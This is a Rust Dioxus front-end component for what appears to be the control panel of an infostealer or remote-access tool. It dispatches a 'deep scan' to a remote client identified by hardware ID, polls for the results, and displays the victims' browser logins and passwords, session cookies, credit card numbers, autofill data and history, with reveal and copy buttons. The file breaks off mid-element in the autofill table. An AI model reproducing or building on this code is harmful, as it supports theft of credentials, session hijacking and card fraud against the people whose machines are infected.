use crate::auth_state::AuthState;
use dioxus::prelude::*;
use shared::models::task::TaskResult;
use shared::models::recovery::{RecoveryResponse, Credential, Cookie as ExtractedCookie, CreditCard, Autofill, History};
use lucide_dioxus::{Shield, RefreshCw, Search, Eye, EyeOff, Clipboard, Check, Globe, TriangleAlert, Cookie, Key, CreditCard as CreditCardIcon, FileText, Clock};
use std::collections::HashSet;

// Browser SVG Icons mapping Lucide theme
#[allow(non_snake_case)]
fn ChromeIcon() -> Element {
    rsx! {
        svg {
            view_box: "0 0 24 24",
            width: "16",
            height: "16",
            fill: "none",
            stroke: "currentColor",
            stroke_width: "2",
            stroke_linecap: "round",
            stroke_linejoin: "round",
            circle { cx: "12", cy: "12", r: "10" }
            circle { cx: "12", cy: "12", r: "4" }
            line { x1: "21.17", y1: "8", x2: "12", y2: "8" }
            line { x1: "3.95", y1: "6.06", x2: "8.54", y2: "14" }
            line { x1: "10.88", y1: "21.94", x2: "15.46", y2: "14" }
        }
    }
}

#[allow(non_snake_case)]
fn EdgeIcon() -> Element {
    rsx! {
        svg {
            view_box: "0 0 24 24",
            width: "16",
            height: "16",
            fill: "none",
            stroke: "currentColor",
            stroke_width: "2",
            stroke_linecap: "round",
            stroke_linejoin: "round",
            path { d: "M2 12C2 6.47715 6.47715 2 12 2C17.5228 2 22 6.47715 22 12C22 17.5228 17.5228 22 12 22" }
            path { d: "M12 2C6 2 4 8 4 12C4 16 7 20 12 20C17 20 20 15 20 12C20 9 16 6 12 6C8 6 6.5 9 6.5 12C6.5 15 9 16 12 16C15 16 16.5 14.5 16.5 13" }
        }
    }
}

#[allow(non_snake_case)]
fn FirefoxIcon() -> Element {
    rsx! {
        svg {
            view_box: "0 0 24 24",
            width: "16",
            height: "16",
            fill: "none",
            stroke: "currentColor",
            stroke_width: "2",
            stroke_linecap: "round",
            stroke_linejoin: "round",
            path { d: "M8.5 14.5A2.5 2.5 0 0 0 11 12c0-1.38-.5-2-1-3-1.072-2.143-.224-4.054 2-6 .5 2.5 2 3.5 2.5 6 .5-1.5 1-2.5 1.5-2.5A6 6 0 0 1 21 15.5a7 7 0 0 1-14 0c0-1.5.5-3 1.5-1" }
            circle { cx: "12", cy: "15", r: "3" }
        }
    }
}

#[allow(non_snake_case)]
fn BrowserIcon(browser: &str) -> Element {
    match browser.to_lowercase().as_str() {
        "chrome" | "google chrome" | "chromium" | "brave" | "vivaldi" | "opera" | "opera gx" => rsx! { ChromeIcon {} },
        "edge" | "microsoft edge" => rsx! { EdgeIcon {} },
        "firefox" | "mozilla firefox" | "librewolf" | "waterfox" | "tor browser" => rsx! { FirefoxIcon {} },
        _ => rsx! { Globe { size: 16 } }
    }
}

#[component]
pub fn Recovery(hwid: String) -> Element {
    let auth = use_context::<AuthState>();
    let mut credentials = use_signal(Vec::<Credential>::new);
    let mut cookies = use_signal(Vec::<ExtractedCookie>::new);
    let mut credit_cards = use_signal(Vec::<CreditCard>::new);
    let mut autofill = use_signal(Vec::<Autofill>::new);
    let mut history = use_signal(Vec::<History>::new);
    
    let mut active_tab = use_signal(|| "logins".to_string());
    
    let mut search_query = use_signal(String::new);
    let mut last_result_id = use_signal(|| 0i64);
    let mut is_loading = use_signal(|| false);
    let mut status_msg = use_signal(|| Some("Ready to perform credential scan.".to_string()));
    let mut is_error = use_signal(|| false);
    
    // UI Interaction States
    let mut revealed_passwords = use_signal(HashSet::<usize>::new);
    let mut copied_field = use_signal(|| None::<(usize, &'static str)>);

    // Initial load when component is mounted (fetch cached credentials)
    let fetch_cached = {
        let hwid = hwid.clone();
        let auth = auth.clone();
        move || {
            let hwid = hwid.clone();
            let auth = auth.clone();
            spawn(async move {
                let api_url = AuthState::api_url();
                if let Some(client) = auth.api_client() {
                    let url = format!("{}/api/clients/{}/results?plugin_id=13&desc=true", api_url, hwid);
                    if let Ok(resp) = client.get(&url).send().await {
                        if let Ok(results) = resp.json::<Vec<TaskResult>>().await {
                            if let Some(first) = results.first() {
                                last_result_id.set(first.id);
                            }
                            for result in results.iter() {
                                if let Some(data) = &result.data {
                                    if let Ok(RecoveryResponse::Data { credentials: creds, cookies: cks, credit_cards: ccs, autofill: af, history: hs }) = serde_json::from_value::<RecoveryResponse>(data.clone()) {
                                        if !creds.is_empty() || !cks.is_empty() || !ccs.is_empty() || !af.is_empty() || !hs.is_empty() {
                                            credentials.set(creds);
                                            cookies.set(cks);
                                            credit_cards.set(ccs);
                                            autofill.set(af);
                                            history.set(hs);
                                            status_msg.set(Some("Loaded cached data from database.".to_string()));
                                            break;
                                        }
                                    }
                                }
                            }
                        }
                    }
                }
            });
        }
    };

    let fetch_cached_clone = fetch_cached.clone();
    use_effect(move || {
        fetch_cached_clone();
    });

    // Polling loop for active tasks results
    let poll_hwid = hwid.clone();
    let auth_poll = auth.clone();
    use_future(move || {
        let poll_hwid = poll_hwid.clone();
        let auth_poll = auth_poll.clone();
        async move {
            loop {
                crate::sleep(std::time::Duration::from_millis(1500)).await;

                if poll_hwid.is_empty() {
                    continue;
                }

                let api_url = AuthState::api_url();
                let url = format!(
                    "{}/api/clients/{}/results?plugin_id=13&since_id={}",
                    api_url,
                    poll_hwid,
                    last_result_id.peek()
                );

                if let Some(client) = auth_poll.api_client() {
                    if let Ok(resp) = client.get(&url).send().await {
                        if let Ok(results) = resp.json::<Vec<TaskResult>>().await {
                            for result in results {
                                if result.id > *last_result_id.peek() {
                                    last_result_id.set(result.id);
                                }

                                if let Some(data) = &result.data {
                                    if let Ok(rec_resp) = serde_json::from_value::<RecoveryResponse>(data.clone()) {
                                        match rec_resp {
                                            RecoveryResponse::Data { credentials: creds, cookies: cks, credit_cards: ccs, autofill: af, history: hs } => {
                                                let c_len = creds.len();
                                                let ck_len = cks.len();
                                                let cc_len = ccs.len();
                                                let af_len = af.len();
                                                let hs_len = hs.len();
                                                
                                                credentials.set(creds);
                                                cookies.set(cks);
                                                credit_cards.set(ccs);
                                                autofill.set(af);
                                                history.set(hs);
                                                
                                                is_loading.set(false);
                                                status_msg.set(Some(format!("Recovered {} Logins, {} Cookies, {} Cards, {} Forms, {} History!", c_len, ck_len, cc_len, af_len, hs_len)));
                                                is_error.set(false);
                                            }
                                            RecoveryResponse::Error(err) => {
                                                status_msg.set(Some(format!("Scan error: {}", err)));
                                                is_error.set(true);
                                                is_loading.set(false);
                                            }
                                        }
                                    }
                                }
                            }
                        }
                    }
                }
            }
        }
    });

    // Trigger Recovery Action
    let handle_scan = {
        let hwid = hwid.clone();
        let auth = auth.clone();
        move |_| {
            let hwid = hwid.clone();
            let auth = auth.clone();
            is_loading.set(true);
            status_msg.set(Some("Dispatched recovery scan to remote client...".to_string()));
            is_error.set(false);

            spawn(async move {
                if let Some(client) = auth.api_client() {
                    let url = format!("{}/api/clients/{}/recovery", AuthState::api_url(), hwid);
                    match client.post(&url).send().await {
                        Ok(resp) => {
                            if resp.status().is_success() {
                                status_msg.set(Some("Scan task successfully sent. Waiting for response...".to_string()));
                            } else {
                                status_msg.set(Some(format!("HTTP Error: {}", resp.status())));
                                is_error.set(true);
                                is_loading.set(false);
                            }
                        }
                        Err(e) => {
                            status_msg.set(Some(format!("Connection error: {}", e)));
                            is_error.set(true);
                            is_loading.set(false);
                        }
                    }
                } else {
                    status_msg.set(Some("Authorization required.".to_string()));
                    is_error.set(true);
                    is_loading.set(false);
                }
            });
        }
    };

    // Copy to Clipboard Action
    let mut handle_copy = move |text: String, idx: usize, field: &'static str| {
        let eval_instance = document::eval(&format!(
            "navigator.clipboard.writeText({:?});",
            text
        ));
        copied_field.set(Some((idx, field)));
        spawn(async move {
            let _ = eval_instance.await;
            crate::sleep(std::time::Duration::from_secs(2)).await;
            if copied_field() == Some((idx, field)) {
                copied_field.set(None);
            }
        });
    };

    // Filter Logic
    let filtered_credentials = credentials().into_iter().enumerate().filter(|(_, c)| {
        let q = search_query().to_lowercase();
        c.browser.to_lowercase().contains(&q)
            || c.url.to_lowercase().contains(&q)
            || c.username.to_lowercase().contains(&q)
    }).collect::<Vec<_>>();
    
    let filtered_cookies = cookies().into_iter().enumerate().filter(|(_, c)| {
        let q = search_query().to_lowercase();
        c.browser.to_lowercase().contains(&q)
            || c.host.to_lowercase().contains(&q)
            || c.name.to_lowercase().contains(&q)
    }).collect::<Vec<_>>();
    
    let filtered_cards = credit_cards().into_iter().enumerate().filter(|(_, c)| {
        let q = search_query().to_lowercase();
        c.browser.to_lowercase().contains(&q)
            || c.name.to_lowercase().contains(&q)
    }).collect::<Vec<_>>();
    
    let filtered_autofill = autofill().into_iter().enumerate().filter(|(_, c)| {
        let q = search_query().to_lowercase();
        c.browser.to_lowercase().contains(&q)
            || c.name.to_lowercase().contains(&q)
            || c.value.to_lowercase().contains(&q)
    }).collect::<Vec<_>>();
    
    let filtered_history = history().into_iter().enumerate().filter(|(_, c)| {
        let q = search_query().to_lowercase();
        c.browser.to_lowercase().contains(&q)
            || c.url.to_lowercase().contains(&q)
            || c.title.to_lowercase().contains(&q)
    }).collect::<Vec<_>>();

    rsx! {
        div {
            style: "display: flex; flex-direction: column; height: 100%; width: 100%; padding: 1.25rem; box-sizing: border-box; overflow: hidden; background: var(--bg); color: var(--text); font-family: 'Inter', sans-serif; gap: 1rem;",
            
            // Premium Styles & Animations Injection
            style {
                r#"
                @keyframes pulse {{
                    0%, 100% {{ opacity: 1; }}
                    50% {{ opacity: .4; }}
                }}
                .animate-pulse {{
                    animation: pulse 1.8s cubic-bezier(0.4, 0, 0.6, 1) infinite;
                }}
                @keyframes spin {{
                    0% {{ transform: rotate(0deg); }}
                    100% {{ transform: rotate(360deg); }}
                }}
                .animate-spin {{
                    animation: spin 1s linear infinite;
                }}
                .credential-row {{
                    transition: all 0.2s ease-in-out;
                    border-bottom: 1px solid rgba(255, 255, 255, 0.03);
                }}
                .credential-row:hover {{
                    background: rgba(255, 255, 255, 0.02) !important;
                }}
                .copy-btn {{
                    opacity: 0.3;
                    transition: opacity 0.15s, color 0.15s;
                    cursor: pointer;
                }}
                .credential-row:hover .copy-btn {{
                    opacity: 0.8;
                }}
                .copy-btn:hover {{
                    opacity: 1 !important;
                    color: var(--accent) !important;
                }}
                .reveal-btn {{
                    opacity: 0.4;
                    transition: opacity 0.15s, color 0.15s;
                    cursor: pointer;
                }}
                .credential-row:hover .reveal-btn {{
                    opacity: 0.8;
                }}
                .reveal-btn:hover {{
                    opacity: 1 !important;
                    color: var(--accent) !important;
                }}
                .premium-glass-card {{
                    background: rgba(15, 23, 42, 0.35);
                    backdrop-filter: blur(16px);
                    border: 1px solid rgba(255, 255, 255, 0.05);
                    border-radius: 12px;
                }}
                .premium-table-header {{
                    background: rgba(255, 255, 255, 0.02);
                    border-bottom: 1px solid rgba(255, 255, 255, 0.06);
                    font-size: 0.72rem;
                    text-transform: uppercase;
                    letter-spacing: 0.05em;
                    font-weight: 600;
                    color: var(--text-muted);
                }}
                .tab-btn {{
                    padding: 0.5rem 0.8rem;
                    font-size: 0.82rem;
                    font-weight: 600;
                    border-radius: 8px;
                    border: 1px solid transparent;
                    transition: all 0.2s;
                    cursor: pointer;
                    display: inline-flex;
                    align-items: center;
                    gap: 6px;
                }}
                .tab-btn.active {{
                    background: var(--accent-glow);
                    border-color: rgba(255, 255, 255, 0.05);
                    color: var(--accent);
                }}
                .tab-btn:not(.active) {{
                    background: transparent;
                    color: var(--text-muted);
                }}
                .tab-btn:not(.active):hover {{
                    background: rgba(255, 255, 255, 0.03);
                    color: var(--text);
                }}
                "#
            }

            // Header Section
            div {
                style: "display: flex; align-items: center; justify-content: space-between; border-bottom: 1px solid var(--border); padding-bottom: 0.75rem; flex-shrink: 0;",
                div {
                    style: "display: flex; align-items: center; gap: 10px;",
                    span {
                        style: "color: var(--accent); display: inline-flex; align-items: center; justify-content: center; background: var(--accent-glow); padding: 8px; border-radius: 10px; border: 1px solid var(--border);",
                        Shield { size: 20 }
                    }
                    div {
                        h2 { style: "margin: 0; font-size: 1.15rem; font-weight: 600; color: var(--text); letter-spacing: -0.01em;",
                            "Full-Spectrum Extraction"
                        }
                        p { style: "margin: 0; font-size: 0.75rem; color: var(--text-muted);",
                            "Scan local profile folders for log-ins, session cookies, credit cards, autofill, and history."
                        }
                    }
                }
                div {
                    style: "display: flex; align-items: center; gap: 8px;",
                    button {
                        style: "background: var(--accent); border: 1px solid transparent; border-radius: 8px; color: #fff; display: inline-flex; align-items: center; gap: 6px; padding: 0.5rem 0.8rem; font-size: 0.8rem; font-weight: 600; cursor: pointer; transition: all 0.2s;",
                        disabled: is_loading(),
                        onclick: handle_scan,
                        if is_loading() {
                            span {
                                class: "animate-spin",
                                style: "display: inline-flex; align-items: center;",
                                RefreshCw { size: 14 }
                            }
                            "Scanning..."
                        } else {
                             span {
                                style: "display: inline-flex; align-items: center;",
                                RefreshCw { size: 14 }
                            }
                            "Trigger Deep Scan"
                        }
                    }
                }
            }

            // Status Bar & Search Filter & Tabs Panel
            div {
                style: "display: flex; gap: 10px; align-items: center; flex-shrink: 0;",
                
                // Tabs
                div {
                    style: "display: flex; background: rgba(0,0,0,0.2); padding: 4px; border-radius: 10px; border: 1px solid rgba(255,255,255,0.05); gap: 2px;",
                    button {
                        class: if active_tab() == "logins" { "tab-btn active" } else { "tab-btn" },
                        onclick: move |_| active_tab.set("logins".to_string()),
                        Key { size: 14 }
                        "Logins ({credentials().len()})"
                    }
                    button {
                        class: if active_tab() == "cookies" { "tab-btn active" } else { "tab-btn" },
                        onclick: move |_| active_tab.set("cookies".to_string()),
                        Cookie { size: 14 }
                        "Cookies ({cookies().len()})"
                    }
                    button {
                        class: if active_tab() == "cards" { "tab-btn active" } else { "tab-btn" },
                        onclick: move |_| active_tab.set("cards".to_string()),
                        CreditCardIcon { size: 14 }
                        "Credit Cards ({credit_cards().len()})"
                    }
                    button {
                        class: if active_tab() == "autofill" { "tab-btn active" } else { "tab-btn" },
                        onclick: move |_| active_tab.set("autofill".to_string()),
                        FileText { size: 14 }
                        "Autofill ({autofill().len()})"
                    }
                    button {
                        class: if active_tab() == "history" { "tab-btn active" } else { "tab-btn" },
                        onclick: move |_| active_tab.set("history".to_string()),
                        Clock { size: 14 }
                        "History ({history().len()})"
                    }
                }

                // Active status message block
                if let Some(msg) = status_msg() {
                    div {
                        style: format!(
                            "flex: 1; display: flex; align-items: center; gap: 8px; padding: 0.45rem 0.9rem; border-radius: 8px; font-size: 0.8rem; transition: all 0.20s; border: 1px solid {}; background: {}; color: {}; margin-left: 10px;",
                            if is_error() { "rgba(239, 68, 68, 0.15)" } else { "rgba(255, 255, 255, 0.03)" },
                            if is_error() { "rgba(239, 68, 68, 0.05)" } else { "rgba(255, 255, 255, 0.01)" },
                            if is_error() { "#f87171" } else { "var(--text-muted)" }
                        ),
                        if is_error() {
                            TriangleAlert { size: 14 }
                        } else {
                            Shield { size: 14 }
                        }
                        span { style: "white-space: nowrap; overflow: hidden; text-overflow: ellipsis;", "{msg}" }
                    }
                }

                // Search Panel
                div {
                    style: "position: relative; display: flex; align-items: center; width: 220px;",
                    input {
                        class: "premium-input",
                        style: "width: 100%; padding: 0.45rem 0.75rem 0.45rem 2rem; font-size: 0.82rem; outline: none; border-radius: 8px;",
                        placeholder: "Search...",
                        value: "{search_query}",
                        oninput: move |e| search_query.set(e.value().clone()),
                    }
                    span {
                        style: "position: absolute; left: 0.65rem; color: var(--text-muted); display: flex; align-items: center; opacity: 0.7;",
                        Search { size: 14 }
                    }
                }
            }

            // Data Grid View
            div {
                class: "premium-glass-card table-container",
                style: "flex: 1; overflow: hidden; display: flex; flex-direction: column;",
                
                if active_tab() == "logins" {
                    // Headings Logins
                    div {
                        class: "premium-table-header",
                        style: "display: grid; grid-template-columns: 120px 2fr 2fr 2fr 80px; padding: 0.75rem 1rem;",
                        span { "Browser" }
                        span { "URL / Host" }
                        span { "Username" }
                        span { "Password" }
                        span { style: "text-align: right;", "Actions" }
                    }

                    // Scrollable Content area
                    div {
                        style: "flex: 1; overflow-y: auto;",
                        if filtered_credentials.is_empty() {
                            div {
                                style: "display: flex; flex-direction: column; align-items: center; justify-content: center; height: 100%; gap: 10px; color: var(--text-muted); padding: 3rem;",
                                span {
                                    class: if is_loading() { "animate-pulse" } else { "" },
                                    style: "color: var(--accent); background: var(--accent-glow); padding: 12px; border-radius: 50%; display: flex; align-items: center; justify-content: center; border: 1px solid var(--border);",
                                    Key { size: 24 }
                                }
                                if is_loading() {
                                    p { style: "margin: 0; font-size: 0.85rem; font-weight: 500;", "Scan is active. Waiting for client to upload recovered credentials..." }
                                } else {
                                    p { style: "margin: 0; font-size: 0.85rem; font-weight: 500;", "No logins recovered yet" }
                                }
                            }
                        } else {
                            {
                                filtered_credentials.iter().map(|(idx, cred)| {
                                    let idx = *idx;
                                    let is_revealed = revealed_passwords().contains(&idx);
                                    let display_pass = if is_revealed {
                                        cred.password.clone()
                                    } else {
                                        "••••••••".to_string()
                                    };

                                    rsx! {
                                        div {
                                            key: "login-{idx}",
                                            class: "credential-row",
                                            style: "display: grid; grid-template-columns: 120px 2fr 2fr 2fr 80px; padding: 0.75rem 1rem; align-items: center; font-size: 0.82rem;",
                                            
                                            // Browser
                                            div {
                                                style: "display: flex; align-items: center; gap: 8px; font-weight: 600; color: var(--text);",
                                                span { style: "opacity: 0.8;", {BrowserIcon(&cred.browser)} }
                                                span { "{cred.browser}" }
                                            }

                                            // URL / Host
                                            div {
                                                style: "font-family: monospace; color: var(--accent); overflow: hidden; text-overflow: ellipsis; white-space: nowrap; padding-right: 1rem;",
                                                a {
                                                    href: "{cred.url}",
                                                    target: "_blank",
                                                    style: "text-decoration: none; color: inherit; hover:underline;",
                                                    title: "{cred.url}",
                                                    "{cred.url}"
                                                }
                                            }

                                            // Username
                                            div {
                                                style: "display: flex; align-items: center; gap: 6px; color: var(--text); overflow: hidden; text-overflow: ellipsis; white-space: nowrap; padding-right: 1rem;",
                                                span {
                                                    title: "{cred.username}",
                                                    style: "overflow: hidden; text-overflow: ellipsis; white-space: nowrap;",
                                                    "{cred.username}"
                                                }
                                                button {
                                                    class: "copy-btn",
                                                    style: "background: none; border: none; padding: 2px; color: var(--text-muted); display: inline-flex; align-items: center;",
                                                    onclick: {
                                                        let user_str = cred.username.clone();
                                                        move |_| handle_copy(user_str.clone(), idx, "username")
                                                    },
                                                    if copied_field() == Some((idx, "username")) {
                                                        span { style: "color: #34d399;", Check { size: 12 } }
                                                    } else {
                                                        span { Clipboard { size: 12 } }
                                                    }
                                                }
                                            }

                                            // Password
                                            div {
                                                style: "display: flex; align-items: center; gap: 6px; font-family: monospace; color: var(--text-muted); overflow: hidden; text-overflow: ellipsis; white-space: nowrap; padding-right: 1rem;",
                                                span {
                                                    style: if is_revealed { "color: var(--text); font-weight: 500;" } else { "letter-spacing: 0.1em; opacity: 0.7;" },
                                                    "{display_pass}"
                                                }
                                                button {
                                                    class: "copy-btn",
                                                    style: "background: none; border: none; padding: 2px; color: var(--text-muted); display: inline-flex; align-items: center;",
                                                    onclick: {
                                                        let pass_str = cred.password.clone();
                                                        move |_| handle_copy(pass_str.clone(), idx, "password")
                                                    },
                                                    if copied_field() == Some((idx, "password")) {
                                                        span { style: "color: #34d399;", Check { size: 12 } }
                                                    } else {
                                                        span { Clipboard { size: 12 } }
                                                    }
                                                }
                                            }

                                            // Actions
                                            div {
                                                style: "display: flex; justify-content: flex-end;",
                                                button {
                                                    class: "reveal-btn",
                                                    style: "background: none; border: none; padding: 4px 8px; color: var(--text-muted); display: inline-flex; align-items: center; border-radius: 4px; hover:background: rgba(255,255,255,0.04);",
                                                    title: if is_revealed { "Hide Password" } else { "Reveal Password" },
                                                    onclick: move |_| {
                                                        let mut revs = revealed_passwords.peek().clone();
                                                        if revs.contains(&idx) {
                                                            revs.remove(&idx);
                                                        } else {
                                                            revs.insert(idx);
                                                        }
                                                        revealed_passwords.set(revs);
                                                    },
                                                    if is_revealed {
                                                        EyeOff { size: 14 }
                                                    } else {
                                                        Eye { size: 14 }
                                                    }
                                                }
                                            }
                                        }
                                    }
                                })
                            }
                        }
                    }
                } else if active_tab() == "cookies" {
                    // Headings Cookies
                    div {
                        class: "premium-table-header",
                        style: "display: grid; grid-template-columns: 120px 2.5fr 2fr 3fr 100px; padding: 0.75rem 1rem;",
                        span { "Browser" }
                        span { "Host" }
                        span { "Name" }
                        span { "Value" }
                        span { style: "text-align: right;", "Actions" }
                    }

                    // Scrollable Content area
                    div {
                        style: "flex: 1; overflow-y: auto;",
                        if filtered_cookies.is_empty() {
                            div {
                                style: "display: flex; flex-direction: column; align-items: center; justify-content: center; height: 100%; gap: 10px; color: var(--text-muted); padding: 3rem;",
                                span {
                                    class: if is_loading() { "animate-pulse" } else { "" },
                                    style: "color: var(--accent); background: var(--accent-glow); padding: 12px; border-radius: 50%; display: flex; align-items: center; justify-content: center; border: 1px solid var(--border);",
                                    Cookie { size: 24 }
                                }
                                if is_loading() {
                                    p { style: "margin: 0; font-size: 0.85rem; font-weight: 500;", "Scan is active. Waiting for client to upload recovered session cookies..." }
                                } else {
                                    p { style: "margin: 0; font-size: 0.85rem; font-weight: 500;", "No session cookies recovered yet" }
                                }
                            }
                        } else {
                            {
                                filtered_cookies.iter().map(|(idx, cookie)| {
                                    let idx = *idx;
                                    let is_revealed = revealed_passwords().contains(&(idx + 100000));
                                    let display_value = if is_revealed {
                                        cookie.value.clone()
                                    } else {
                                        let v = cookie.value.clone();
                                        if v.len() > 8 {
                                            format!("{}••••••••", &v[0..8])
                                        } else {
                                            "••••••••".to_string()
                                        }
                                    };

                                    rsx! {
                                        div {
                                            key: "cookie-{idx}",
                                            class: "credential-row",
                                            style: "display: grid; grid-template-columns: 120px 2.5fr 2fr 3fr 100px; padding: 0.75rem 1rem; align-items: center; font-size: 0.82rem;",
                                            
                                            // Browser
                                            div {
                                                style: "display: flex; align-items: center; gap: 8px; font-weight: 600; color: var(--text);",
                                                span { style: "opacity: 0.8;", {BrowserIcon(&cookie.browser)} }
                                                span { "{cookie.browser}" }
                                            }

                                            // Host
                                            div {
                                                style: "font-family: monospace; color: var(--accent); overflow: hidden; text-overflow: ellipsis; white-space: nowrap; padding-right: 1rem;",
                                                "{cookie.host}"
                                            }

                                            // Name
                                            div {
                                                style: "display: flex; align-items: center; gap: 6px; color: var(--text); overflow: hidden; text-overflow: ellipsis; white-space: nowrap; padding-right: 1rem;",
                                                span {
                                                    title: "{cookie.name}",
                                                    style: "overflow: hidden; text-overflow: ellipsis; white-space: nowrap;",
                                                    "{cookie.name}"
                                                }
                                            }

                                            // Value
                                            div {
                                                style: "display: flex; align-items: center; gap: 6px; font-family: monospace; color: var(--text-muted); overflow: hidden; text-overflow: ellipsis; white-space: nowrap; padding-right: 1rem;",
                                                span {
                                                    title: if is_revealed { cookie.value.clone() } else { "".to_string() },
                                                    style: if is_revealed { "color: var(--text); font-weight: 500; overflow: hidden; text-overflow: ellipsis; white-space: nowrap;" } else { "letter-spacing: 0.05em; opacity: 0.7;" },
                                                    "{display_value}"
                                                }
                                                button {
                                                    class: "copy-btn",
                                                    style: "background: none; border: none; padding: 2px; color: var(--text-muted); display: inline-flex; align-items: center; margin-left: auto;",
                                                    onclick: {
                                                        let val_str = cookie.value.clone();
                                                        move |_| handle_copy(val_str.clone(), idx + 100000, "cookie_val")
                                                    },
                                                    if copied_field() == Some((idx + 100000, "cookie_val")) {
                                                        span { style: "color: #34d399;", Check { size: 12 } }
                                                    } else {
                                                        span { Clipboard { size: 12 } }
                                                    }
                                                }
                                            }

                                            // Actions
                                            div {
                                                style: "display: flex; justify-content: flex-end;",
                                                button {
                                                    class: "reveal-btn",
                                                    style: "background: none; border: none; padding: 4px 8px; color: var(--text-muted); display: inline-flex; align-items: center; border-radius: 4px; hover:background: rgba(255,255,255,0.04);",
                                                    title: if is_revealed { "Hide Value" } else { "Reveal Value" },
                                                    onclick: move |_| {
                                                        let key = idx + 100000;
                                                        let mut revs = revealed_passwords.peek().clone();
                                                        if revs.contains(&key) {
                                                            revs.remove(&key);
                                                        } else {
                                                            revs.insert(key);
                                                        }
                                                        revealed_passwords.set(revs);
                                                    },
                                                    if is_revealed {
                                                        EyeOff { size: 14 }
                                                    } else {
                                                        Eye { size: 14 }
                                                    }
                                                }
                                            }
                                        }
                                    }
                                })
                            }
                        }
                    }
                } else if active_tab() == "cards" {
                    // Headings Credit Cards
                    div {
                        class: "premium-table-header",
                        style: "display: grid; grid-template-columns: 120px 2fr 1fr 2fr 80px; padding: 0.75rem 1rem;",
                        span { "Browser" }
                        span { "Name on Card" }
                        span { "Expires" }
                        span { "Card Number" }
                        span { style: "text-align: right;", "Actions" }
                    }

                    // Scrollable Content area
                    div {
                        style: "flex: 1; overflow-y: auto;",
                        if filtered_cards.is_empty() {
                            div {
                                style: "display: flex; flex-direction: column; align-items: center; justify-content: center; height: 100%; gap: 10px; color: var(--text-muted); padding: 3rem;",
                                span {
                                    class: if is_loading() { "animate-pulse" } else { "" },
                                    style: "color: var(--accent); background: var(--accent-glow); padding: 12px; border-radius: 50%; display: flex; align-items: center; justify-content: center; border: 1px solid var(--border);",
                                    CreditCardIcon { size: 24 }
                                }
                                if is_loading() {
                                    p { style: "margin: 0; font-size: 0.85rem; font-weight: 500;", "Scan is active. Extracting credit cards..." }
                                } else {
                                    p { style: "margin: 0; font-size: 0.85rem; font-weight: 500;", "No credit cards recovered yet" }
                                }
                            }
                        } else {
                            {
                                filtered_cards.iter().map(|(idx, card)| {
                                    let idx = *idx;
                                    let is_revealed = revealed_passwords().contains(&(idx + 200000));
                                    let display_number = if is_revealed {
                                        card.number.clone()
                                    } else {
                                        "•••• •••• •••• ••••".to_string()
                                    };

                                    rsx! {
                                        div {
                                            key: "card-{idx}",
                                            class: "credential-row",
                                            style: "display: grid; grid-template-columns: 120px 2fr 1fr 2fr 80px; padding: 0.75rem 1rem; align-items: center; font-size: 0.82rem;",
                                            
                                            // Browser
                                            div {
                                                style: "display: flex; align-items: center; gap: 8px; font-weight: 600; color: var(--text);",
                                                span { style: "opacity: 0.8;", {BrowserIcon(&card.browser)} }
                                                span { "{card.browser}" }
                                            }

                                            // Name
                                            div {
                                                style: "color: var(--text); font-weight: 500; overflow: hidden; text-overflow: ellipsis; white-space: nowrap; padding-right: 1rem;",
                                                "{card.name}"
                                            }

                                            // Expires
                                            div {
                                                style: "color: var(--text-muted);",
                                                "{card.month}/{card.year}"
                                            }

                                            // Number
                                            div {
                                                style: "display: flex; align-items: center; gap: 6px; font-family: monospace; color: var(--accent); overflow: hidden; text-overflow: ellipsis; white-space: nowrap; padding-right: 1rem;",
                                                span {
                                                    style: if is_revealed { "color: var(--accent); font-weight: 500;" } else { "letter-spacing: 0.1em; opacity: 0.7;" },
                                                    "{display_number}"
                                                }
                                                button {
                                                    class: "copy-btn",
                                                    style: "background: none; border: none; padding: 2px; color: var(--text-muted); display: inline-flex; align-items: center;",
                                                    onclick: {
                                                        let val_str = card.number.clone();
                                                        move |_| handle_copy(val_str.clone(), idx + 200000, "cc_val")
                                                    },
                                                    if copied_field() == Some((idx + 200000, "cc_val")) {
                                                        span { style: "color: #34d399;", Check { size: 12 } }
                                                    } else {
                                                        span { Clipboard { size: 12 } }
                                                    }
                                                }
                                            }

                                            // Actions
                                            div {
                                                style: "display: flex; justify-content: flex-end;",
                                                button {
                                                    class: "reveal-btn",
                                                    style: "background: none; border: none; padding: 4px 8px; color: var(--text-muted); display: inline-flex; align-items: center; border-radius: 4px; hover:background: rgba(255,255,255,0.04);",
                                                    title: if is_revealed { "Hide Number" } else { "Reveal Number" },
                                                    onclick: move |_| {
                                                        let key = idx + 200000;
                                                        let mut revs = revealed_passwords.peek().clone();
                                                        if revs.contains(&key) {
                                                            revs.remove(&key);
                                                        } else {
                                                            revs.insert(key);
                                                        }
                                                        revealed_passwords.set(revs);
                                                    },
                                                    if is_revealed {
                                                        EyeOff { size: 14 }
                                                    } else {
                                                        Eye { size: 14 }
                                                    }
                                                }
                                            }
                                        }
                                    }
                                })
                            }
                        }
                    }
                } else if active_tab() == "autofill" {
                    // Headings Autofill
                    div {
                        class: "premium-table-header",
                        style: "display: grid; grid-template-columns: 120px 2fr 3fr 80px; padding: 0.75rem 1rem;",
                        span { "Browser" }
                        span { "Field Name" }
                        span { "Value" }
                        span { style: "text-align: right;", "Actions" }
                    }

                    // Scrollable Content area
                    div {
                        style: "flex: 1; overflow-y: auto;",
                        if filtered_autofill.is_empty() {
                            div {
                                style: "display: flex; flex-direction: column; align-items: center; justify-content: center; height: 100%; gap: 10px; color: var(--text-muted); padding: 3rem;",
                                span {
                                    class: if is_loading() { "animate-pulse" } else { "" },
                                    style: "color: var(--accent); background: var(--accent-glow); padding: 12px; border-radius: 50%; display: flex; align-items: center; justify-content: center; border: 1px solid var(--border);",
                                    FileText { size: 24 }
                                }
                                if is_loading() {
                                    p { style: "margin: 0; font-size: 0.85rem; font-weight: 500;", "Scan is active. Extracting autofill form history..." }
                                } else {
                                    p { style: "margin: 0; font-size: 0.85rem; font-weight: 500;", "No autofill data recovered yet" }
                                }
                            }
                        } else {
                            {
                                filtered_autofill.iter().map(|(idx, field)| {
                                    let idx = *idx;

                                    rsx! {
                                        div {
                                            key: "auto-{idx}",
                                            class: "credential-row",
                                            style: "display: grid; grid-template-columns: 120px 2fr 3fr 80px; padding: 0.75rem 1rem; align-items: center; font-size: 0.82rem;",
                                            
                                            // Browser
                                            div {
                                                style: "display: flex; align-items: center; gap: 8px; font-weight: 600; color: var(--text);",
                                                span { style: "opacity: 0.8;", {BrowserIcon(&field.browser)} }
                                                span { "{field.browser}" }
                                            }

                                            // Name
                                            div {
